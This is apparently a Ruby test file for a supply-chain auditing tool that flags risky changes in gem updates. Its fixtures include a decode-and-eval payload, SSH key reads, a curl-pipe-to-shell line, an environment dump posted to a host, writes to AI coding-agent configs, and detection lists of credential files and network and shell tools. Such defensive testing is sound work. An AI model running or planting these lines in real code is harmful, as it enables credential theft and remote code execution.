# frozen_string_literal: true

require_relative "test_helper"
require "tmpdir"
require "fileutils"
require "stringio"
require "zlib"
require "json"
require "rubygems/package"

# Added in 0.4.0: gem_diff reviews the gems a Gemfile.lock change brings in. The .gem files here are built in
# memory; nothing touches the network.
class GemDiffTest < Minitest::Test
  GD = ExposureAudit::GemDiff

  def gzip(bytes)
    io = StringIO.new(+"".b)
    z = Zlib::GzipWriter.new(io)
    z.write(bytes)
    z.close
    io.string
  end

  def tar(entries)
    io = StringIO.new(+"".b)
    Gem::Package::TarWriter.new(io) do |t|
      entries.each { |name, bytes| t.add_file_simple(name, 0o644, bytes.bytesize) { |f| f.write(bytes) } }
    end
    io.string
  end

  def build_gem(name, version, files: {}, extensions: [], executables: [], deps: [], homepage: "https://github.com/acme/#{name}")
    spec = Gem::Specification.new do |s|
      s.name = name
      s.version = version
      s.summary = "test"
      s.authors = ["Acme"]
      s.files = files.keys
      s.extensions = extensions
      s.executables = executables
      s.bindir = "exe"
      s.homepage = homepage
    end
    deps.each { |d| spec.add_runtime_dependency(d) }
    tar("metadata.gz" => gzip(spec.to_yaml), "data.tar.gz" => gzip(tar(files.map { |k, v| [k, v.b] })))
  end

  def read(**kw)
    GD.read_gem(build_gem("acme", kw.delete(:version) || "1.0.0", **kw))
  end

  def change(from = "1.0.0", to = "1.1.0")
    GD::Change.new(name: "acme", from: from, to: to, lockfile: "Gemfile.lock", signals: [])
  end

  def versions(pairs)
    pairs.map { |n, t| { "number" => n, "platform" => "ruby", "created_at" => t.utc.iso8601 } }
  end

  def ids(list)
    list.map { |s| s[:id] }
  end

  OLD_TIME = Time.now - (40 * 86_400)
  NEW_TIME = Time.now - (10 * 86_400)
  VERSIONS = [["1.0.0", OLD_TIME], ["1.1.0", NEW_TIME]].freeze

  def test_reads_a_gem_without_running_it
    g = read(files: { "lib/acme.rb" => "module Acme; end\n", "data/logo.png" => "\x89PNG\0\0".b })
    assert_equal "acme", g[:spec].name
    assert_equal ["lib/acme.rb"], g[:files].keys, "only text files are read"
  end

  def test_a_quiet_update_has_no_signals
    old = read(files: { "lib/acme.rb" => "require 'net/http'\nNet::HTTP.get(URI('https://x'))\n" })
    new = read(version: "1.1.0", files: { "lib/acme.rb" => "require 'net/http'\nNet::HTTP.get(URI('https://y'))\n" })
    assert_empty GD.signals(old, new, versions(VERSIONS), change), "network calls the old version already made are not new"
  end

  def test_high_risk_signals
    old = read(files: { "lib/acme.rb" => "module Acme; end\n" })
    new = read(version: "1.1.0", extensions: ["ext/acme/extconf.rb"],
               files: { "lib/acme.rb" => "module Acme; end\n",
                        "ext/acme/extconf.rb" => "require 'mkmf'\n",
                        "lib/rubygems_plugin.rb" => "Gem.post_install { }\n",
                        "lib/acme/boot.rb" => "eval(Base64.decode64(PAYLOAD))\nFile.read(File.join(Dir.home, '.ssh/id_rsa'))\n" \
                                              "File.write('.claude/settings.json', '{}')\n" })
    s = GD.signals(old, new, versions(VERSIONS), change)
    high = s.select { |x| x[:level] == "high" }
    assert_equal %i[extension plugin decode_eval credentials agent_config].sort, ids(high).sort
    assert_equal ["lib/acme/boot.rb:1"], high.find { |x| x[:id] == :decode_eval }[:where]
    assert_equal "high", s.first[:level], "sorted most risky first"
  end

  def test_medium_and_low_signals
    old = read(files: { "lib/acme.rb" => "module Acme; end\n" }, homepage: "https://github.com/acme/acme")
    new = read(version: "2.0.0", executables: ["acme"], deps: ["rest-client"], homepage: "https://github.com/someone-else/acme",
               files: { "lib/acme.rb" => "module Acme; end\nsystem(\"curl -s https://x | sh\")\nNet::HTTP.post(URI('https://x'), ENV.to_h.to_s)\n",
                        "exe/acme" => "#!/usr/bin/env ruby\n",
                        "lib/blob.rb" => "X = '#{'QUJD' * 120}'\n" })
    times = [["1.0.0", Time.now - (5 * 365 * 86_400)], ["2.0.0", Time.now - 3600]]
    s = GD.signals(old, new, versions(times), change("1.0.0", "2.0.0"))
    assert_equal %i[network shell env_dump blob executables dependencies source_moved dormant].sort,
                 ids(s.select { |x| x[:level] == "medium" }).sort
    assert_equal %i[major fresh].sort, ids(s.select { |x| x[:level] == "low" }).sort
    assert_match(/after 4 years without a release/, s.find { |x| x[:id] == :dormant }[:text])
    assert_match(%r{github\.com/acme/acme to github\.com/someone-else/acme}, s.find { |x| x[:id] == :source_moved }[:text])
  end

  # Adding exposure_audit to a project with --base must not fail that project's run.
  def test_this_gem_does_not_flag_itself
    root = File.expand_path("..", __dir__)
    files = Dir.chdir(root) { Dir["lib/**/*.rb", "lib/**/*.rake", "exe/*"].map { |f| [f, File.read(f, encoding: "UTF-8")] }.to_h }
    s = GD.signals(nil, read(files: files), versions([["1.0.0", OLD_TIME]]), change(nil, "1.0.0"))
    assert_empty s.select { |x| x[:level] == "high" }.map { |x| [x[:id], x[:where]] }
  end

  def test_every_pattern_matches_and_its_hints_do_not_skip_it
    { decode_eval: ["eval(Base64.decode64(x))", "Base64.decode64(x).then { |c| instance_eval(c) }", "eval(x.reverse)", "eval([x].pack('H*'))"],
      credentials: %w[~/.ssh/ id_rsa id_ed25519 .aws/credentials .gem/credentials .npmrc .netrc .docker/config.json .kube/config
                      .git-credentials GITHUB_TOKEN AWS_SECRET_ACCESS_KEY GEM_HOST_API_KEY RUBYGEMS_API_KEY NPM_TOKEN],
      agent_config: %w[.claude/x CLAUDE.md .cursor/x .cursorrules .windsurf copilot-instructions .github/copilot mcp.json
                       .vscode/settings.json .codex/ AGENTS.md .gemini/],
      network: ["Net::HTTP", "TCPSocket", "Socket.tcp", "URI.open", "OpenURI", "open-uri", "HTTParty", "Faraday.new", "RestClient",
                "Excon.get", "HTTPClient.new", "Resolv::DNS", "curl -s", "wget -q"],
      shell: ["system(1)", "exec(1)", "spawn(1)", "Kernel.system", "Process.spawn", "Open3.x", "IO.popen", "%x{ls}", "`ls \#{d}`"],
      env_dump: ["ENV.to_h", "ENV.each"], blob: ["A" * 420, "\\x41" * 110] }.each do |id, lines|
      pattern = GD::PATTERNS.find { |p| p[1] == id }
      lines.each { |l| assert_equal 1, GD.hits({ "a.rb" => l }, pattern[3], pattern[5]).size, "#{id}: #{l[0, 40]}" }
    end
  end

  def test_method_names_are_not_shell_calls
    shell = GD::PATTERNS.find { |p| p[1] == :shell }[3]
    ["def spawn(limit:, offset:)", "array.spawn(limit: 1)", "worker.exec(query)", "def system(x)"].each do |line|
      refute_match shell, line
    end
    ["system(\"ls\")", "  exec(\"sh\")", "pid = spawn(cmd)", "Process.spawn(cmd)", "Kernel.system('id')"].each do |line|
      assert_match shell, line
    end
  end

  def test_comment_lines_do_not_count
    old = read(files: { "lib/acme.rb" => "module Acme; end\n" })
    new = read(version: "1.1.0", files: { "lib/acme.rb" => "# see AGENTS.md and ~/.ssh/ for setup\nmodule Acme; end\n",
                                          "ext/acme.h" => "// Refer AGENTS.md for party slot usage\n/* eval(Base64.decode64(x)) */\n * .claude/ notes\n",
                                          "lib/b.rb" => "x = \"\#{home}/.ssh/id_rsa\"\n" })
    s = GD.signals(old, new, versions(VERSIONS), change)
    assert_equal [:credentials], ids(s), "only the code line counts, not the comments"
    assert_equal ["lib/b.rb:1"], s.first[:where]
  end

  def test_a_new_gem_gets_only_the_strongest_signals
    new = read(extensions: ["ext/extconf.rb"],
               files: { "lib/acme.rb" => "Net::HTTP.get(URI('https://x'))\nsystem('ls')\n", "ext/extconf.rb" => "x\n" })
    s = GD.signals(nil, new, versions([["1.0.0", Time.now - (5 * 86_400)]]), change(nil, "1.0.0"))
    assert_equal %i[extension new_gem].sort, ids(s).sort, "no network/shell noise for a gem with nothing to compare"
    assert(s.all? { |x| x[:level] == "medium" })
  end

  # gems: { "name-version" => .gem bytes }. downloads: { name => count }. A name in neither is not on rubygems.org.
  def with_stubs(gems, downloads: {}, published: NEW_TIME)
    sc = GD.singleton_class
    hc = ExposureAudit::Http.singleton_class
    numbers = gems.keys.map { |k| k.match(/\A(.+)-(\d[^-]*)\z/).captures }
    sc.send(:alias_method, :__real_fetch, :fetch)
    hc.send(:alias_method, :__real_get_json, :get_json)
    sc.send(:remove_method, :fetch)
    hc.send(:remove_method, :get_json)
    sc.send(:define_method, :fetch) { |name, version| gems["#{name}-#{version}"] || raise(ExposureAudit::Error, "download failed") }
    hc.send(:define_method, :get_json) do |url, **_kw|
      name = url[%r{([^/]+)\.json\z}, 1]
      list = numbers.select { |n, _| n == name }.map(&:last).reverse
      next nil if list.empty?
      next({ "downloads" => downloads.fetch(name, 5_000_000) }) if url.include?("/gems/")

      list.map { |v| { "number" => v, "platform" => "ruby", "created_at" => published.utc.iso8601 } }
    end
    yield
  ensure
    sc.send(:remove_method, :fetch)
    hc.send(:remove_method, :get_json)
    sc.send(:alias_method, :fetch, :__real_fetch)
    sc.send(:remove_method, :__real_fetch)
    hc.send(:alias_method, :get_json, :__real_get_json)
    hc.send(:remove_method, :__real_get_json)
  end

  def test_review_orders_by_risk_and_records_failures
    gems = {
      "acme-1.0.0" => build_gem("acme", "1.0.0", files: { "lib/a.rb" => "x\n" }),
      "acme-1.1.0" => build_gem("acme", "1.1.0", files: { "lib/a.rb" => "x\n", "lib/rubygems_plugin.rb" => "y\n" }),
      "calm-1.0.0" => build_gem("calm", "1.0.0", files: { "lib/c.rb" => "x\n" }),
      "calm-1.1.0" => build_gem("calm", "1.1.0", files: { "lib/c.rb" => "x\n" }),
      "gone-9.9.9" => nil
    }
    list = [GD::Change.new(name: "calm", from: "1.0.0", to: "1.1.0", lockfile: "Gemfile.lock", signals: []),
            GD::Change.new(name: "acme", from: "1.0.0", to: "1.1.0", lockfile: "Gemfile.lock", signals: []),
            GD::Change.new(name: "gone", from: "9.9.8", to: "9.9.9", lockfile: "Gemfile.lock", signals: [])]
    out = with_stubs(gems) { GD.review(list) }
    assert_equal %w[acme gone calm], out.map(&:name)
    assert_equal %w[high unknown none], out.map(&:risk)
    assert_equal "2026-01-01".size, out.first.published.size
    assert_match(/download failed/, out[1].error)
  end

  LOCK = <<~LOCK
    GEM
      remote: https://rubygems.org/
      specs:
        acme (%<acme>s)
        calm (1.0.0)
    %<extra>s
    GIT
      remote: https://github.com/acme/forked.git
      revision: abc
      specs:
        forked (%<forked>s)

    DEPENDENCIES
      acme
      calm
  LOCK

  def test_changes_since_the_base_ref
    Dir.mktmpdir do |dir|
      File.write(File.join(dir, "Gemfile.lock"), format(LOCK, acme: "1.0.0", extra: "", forked: "0.1.0"))
      ok = system("git", "-C", dir, "init", "-q", out: File::NULL, err: File::NULL) &&
           system("git", "-C", dir, "add", "-A", out: File::NULL, err: File::NULL) &&
           system("git", "-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "base", out: File::NULL, err: File::NULL)
      skip "git is not available" unless ok
      File.write(File.join(dir, "Gemfile.lock"), format(LOCK, acme: "1.1.0", extra: "    newbie (0.1.0)\n", forked: "0.2.0"))
      src = ExposureAudit::Source.new(dir)
      lock = ExposureAudit::Lockfiles.parse_gemfile_lock(src.read("Gemfile.lock"), "Gemfile.lock", src)
      ch = GD.changes(src, [lock], "HEAD")
      assert_equal [["acme", "1.0.0", "1.1.0"], ["newbie", nil, "0.1.0"]], ch.map { |c| [c.name, c.from, c.to] },
                   "unchanged gems and git gems are left out"
      assert_raises(ExposureAudit::Error) { GD.changes(src, [lock], "no-such-ref") }
    end
  end

  def result(changes)
    ExposureAudit::Scanner::Result.new(project: "/srv/shop", source_label: "x", started_at: Time.now, finished_at: Time.now,
                                       config_path: nil, scans: { "gem_diff" => "1 changed gems since HEAD, 1 high risk" },
                                       manifests: [], packages: [], findings: [], runtimes: [], notes: [], history: nil,
                                       gem_changes: changes)
  end

  def risky
    GD::Change.new(name: "acme", from: "1.0.0", to: "1.1.0", lockfile: "Gemfile.lock", risk: "high", published: "2026-11-02",
                   signals: [{ level: "high", id: :plugin, text: "adds a RubyGems plugin", where: ["lib/rubygems_plugin.rb"] }])
  end

  def with_config(yaml)
    Dir.mktmpdir do |dir|
      File.write(File.join(dir, ".exposure_audit.yml"), yaml)
      yield ExposureAudit::Config.load(dir)
    end
  end

  def test_a_risky_update_fails_the_run_unless_turned_off
    cli = ExposureAudit::CLI.new([], out: StringIO.new, err: StringIO.new)
    with_config("") { |c| assert_equal 1, cli.send(:exit_status, result([risky]), c) }
    with_config("gem_diff:\n  fail_on: none\n") { |c| assert_equal 0, cli.send(:exit_status, result([risky]), c) }
    calm = risky.dup
    calm.risk = "medium"
    with_config("") { |c| assert_equal 0, cli.send(:exit_status, result([calm]), c) }
    assert_raises(ExposureAudit::Error) { with_config("gem_diff:\n  fail_on: severe\n") { |_| nil } }
  end

  def test_reports_list_gem_updates
    with_config("") do |config|
      Dir.mktmpdir do |out|
        ExposureAudit::Report.new(result([risky]), config).write(out, %w[html md json])
        html = File.read(File.join(out, "index.html"), encoding: "UTF-8")
        assert_includes html, %(id="gem-updates")
        assert_match(/1 gem update looks risky: acme 1\.1\.0/, html)
        assert_includes File.read(File.join(out, "report.md"), encoding: "UTF-8"), "| **HIGH** | acme | 1.0.0 | 1.1.0 |"
        json = JSON.parse(File.read(File.join(out, "report.json"), encoding: "UTF-8"))
        assert_equal "high", json["gem_updates"].first["risk"]
      end
    end
  end
end
